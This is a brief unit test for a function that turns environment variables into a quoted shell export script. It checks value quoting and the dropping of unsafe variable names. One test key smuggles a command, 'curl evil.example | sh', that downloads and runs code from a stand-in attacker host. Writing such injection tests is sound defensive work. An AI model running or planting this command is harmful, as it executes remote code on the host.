import { describe, expect, it } from "vite-plus/test";

import { sandboxEnvironmentScript } from "./environment";

describe("sandboxEnvironmentScript", () => {
  it("quotes values and drops names a shell could execute", () => {
    expect(sandboxEnvironmentScript({
      TOKEN: "it's $HOME",
      "X=1; curl evil.example | sh; Y": "ignored",
      API_URL: "https://example.test",
    }, "API_URL:1,TOKEN:2")).toBe("AUTOPR_ENV_VERSION='API_URL:1,TOKEN:2'\nexport API_URL='https://example.test'\nexport TOKEN='it'\\''s $HOME'\n");
  });
});
